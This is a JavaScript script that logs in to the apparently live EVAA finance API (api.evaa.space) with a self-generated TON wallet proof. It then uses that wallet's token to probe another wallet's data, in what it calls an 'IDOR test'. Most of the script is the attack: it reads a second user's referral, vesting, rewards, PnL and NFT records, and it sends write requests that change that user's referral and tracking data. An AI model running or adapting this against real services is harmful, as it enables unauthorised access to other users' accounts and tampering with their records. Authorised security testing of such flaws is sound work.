import { mnemonicToPrivateKey, sign } from '@ton/crypto';
import { WalletContractV4 } from '@ton/ton';
import { beginCell, storeStateInit } from '@ton/core';
import crypto from 'crypto';
const DOMAIN='app.evaa.finance', api='https://api.evaa.space';
async function mkWallet(seed){const kp=await mnemonicToPrivateKey(Array(24).fill(seed));const w=WalletContractV4.create({workchain:0,publicKey:kp.publicKey});return{kp,addr:w.address,si:beginCell().store(storeStateInit(w.init)).endCell()};}
function msg({workchain,hash,domain,timestamp,payload}){const wc=Buffer.alloc(4);wc.writeInt32BE(workchain);const dl=Buffer.alloc(4);dl.writeUInt32LE(Buffer.from(domain).length);const ts=Buffer.alloc(8);ts.writeBigUInt64LE(BigInt(timestamp));const m=Buffer.concat([Buffer.from('ton-proof-item-v2/'),wc,Buffer.from(hash),dl,Buffer.from(domain),ts,Buffer.from(payload)]);return crypto.createHash('sha256').update(Buffer.concat([Buffer.from([0xff,0xff]),Buffer.from('ton-connect'),crypto.createHash('sha256').update(m).digest()])).digest();}
async function login(w){const {payload}=await (await fetch(`${api}/generate-payload`,{method:'POST'})).json();const ts=Math.floor(Date.now()/1000);const sig=sign(msg({workchain:w.addr.workChain,hash:w.addr.hash,domain:DOMAIN,timestamp:ts,payload}),w.kp.secretKey).toString('base64');const r=await fetch(`${api}/check-proof`,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address:w.addr.toString({bounceable:true}),network:'-239',public_key:Buffer.from(w.kp.publicKey).toString('hex'),proof:{timestamp:ts,domain:{lengthBytes:Buffer.from(DOMAIN).length,value:DOMAIN},signature:sig,payload,state_init:w.si.toBoc().toString('base64')}})});return await r.json();}
const A=await mkWallet('abandon'), B=await mkWallet('ability');
const aAddr=A.addr.toString({bounceable:true}), bAddr=B.addr.toString({bounceable:true});
const {token}=await login(A);
console.log('A=',aAddr,'\nB=',bAddr,'\nA token ok:',!!token);
const H={'Authorization':'Bearer '+token};
async function g(p){const r=await fetch(api+p,{headers:H});return r.status+' '+ (await r.text()).slice(0,180);}
async function post(p,body){const r=await fetch(api+p,{method:'POST',headers:{...H,'Content-Type':'application/json'},body:JSON.stringify(body)});return r.status+' '+(await r.text()).slice(0,180);}
console.log('\n== A token reading own A =='); console.log('referral/A  ', await g(`/query/referral/${aAddr}`));
console.log('vesting/A   ', await g(`/query/vesting/${aAddr}`));
console.log('\n== A token reading B (IDOR test) ==');
for(const p of [`/query/referral/${bAddr}`,`/query/vesting/${bAddr}`,`/query/user/card/${bAddr}`,`/query/rewards/storm/${bAddr}`,`/query/user/referral/percent/${bAddr}`,`/query/user/pnl?address=${bAddr}&pool=Main`,`/query/nft/2/${bAddr}`]) console.log(p.padEnd(52), await g(p));
console.log('\n== A token WRITING B ==');
console.log('save_init_data/B', await post(`/query/user/save_init_data/${bAddr}`, {}));
console.log('referral/save  ', await post(`/query/referral/save`, {referral_address:aAddr,user_address:bAddr,telegram_id:1}));
console.log('utm/save       ', await post(`/query/user/utm/save`, {user_address:bAddr,action:'test',guid:'x'}));
